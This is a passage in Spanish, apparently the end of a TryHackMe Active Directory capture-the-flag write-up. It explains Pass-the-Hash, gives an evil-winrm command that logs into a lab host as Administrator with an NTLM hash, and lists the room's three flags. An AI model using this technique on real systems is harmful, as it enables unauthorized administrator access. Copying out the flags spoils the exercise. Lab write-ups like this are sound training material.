Para esto, usamos la técnica conocida como **Pass-the-Hash (PtH)**, que nos permite usar el hash NTLM directamente como si fuera la contraseña, evitando el proceso normal de autenticación Kerberos/NTLM.  
Esta técnica es especialmente poderosa porque:

- No requiere crackear el hash
    
- Funciona con la mayoría de los servicios de Windows
    
- Proporciona acceso total si el hash pertenece a un administrador de dominio
    

Con el hash NTLM del usuario `Administrator`, podemos autenticarnos al sistema objetivo y obtener acceso privilegiado.

```
 evil-winrm -i 10.64.131.60  -H 0e0363213e37b94221497260b0bcb4fc -u Administrator
```

FLAGS

- svc-admin: TryHackMe{K3rb3r0s_Pr3_4uth}
    
- backup: TryHackMe{B4ckM3UpSc0tty!}
    
- Administrator: TryHackMe{4ctiveD1rectoryM4st3r}